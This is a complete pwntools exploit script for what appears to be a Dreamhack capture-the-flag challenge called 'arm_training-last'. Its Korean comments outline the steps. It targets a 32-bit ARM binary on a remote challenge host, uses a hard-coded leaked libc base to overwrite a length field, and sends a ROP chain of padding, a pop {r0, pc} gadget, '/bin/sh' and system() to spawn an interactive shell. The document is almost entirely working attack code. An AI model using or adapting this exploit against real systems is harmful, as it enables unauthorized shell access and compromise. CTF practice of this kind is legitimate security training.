from pwn import *

context.clear(
    arch="arm",
    bits=32,
    os="linux",
    endian="little"
)

HOST = "host3.dreamhack.games"
PORT = 21552  # 현재 발급된 포트

e = ELF("./arm_training-last")
libc = ELF("./libc.so.6")

p = remote(HOST, PORT)

# 방금 원격에서 leak으로 확인한 libc base
libc.address = 0x3fe20000

# libc 내부 gadget offset
pop_r0_pc = libc.address + 0x15178c

# libc.address를 설정했으므로 실제 런타임 주소로 계산됨
system_addr = libc.sym["system"]
binsh_addr = next(libc.search(b"/bin/sh\x00"))

log.info(f"libc base     = {hex(libc.address)}")
log.info(f"pop {{r0,pc}} = {hex(pop_r0_pc)}")
log.info(f"system        = {hex(system_addr)}")
log.info(f"/bin/sh       = {hex(binsh_addr)}")

# nbytes[0]을 20에서 0x7e로 덮기
p.sendafter(b"(y/n) ", b"y\n")
p.recvuntil(b"Press enter when you want to stop\n")

for i in range(24):
    p.recvuntil(b"~", timeout=3)
    log.info(f"training: {i + 1}/24")

# 운동 반복 종료
p.send(b"\n")

# 바깥 반복문 종료
p.sendafter(b"(y/n) ", b"n\n")
p.recvuntil(b"Give me all your ARM Power!!\n")

# ARM32 ROP:
# pop {r0, pc}
# r0 = "/bin/sh"
# pc = system
payload  = b"A" * 52
payload += p32(pop_r0_pc)
payload += p32(binsh_addr)
payload += p32(system_addr)

p.send(payload)
p.interactive()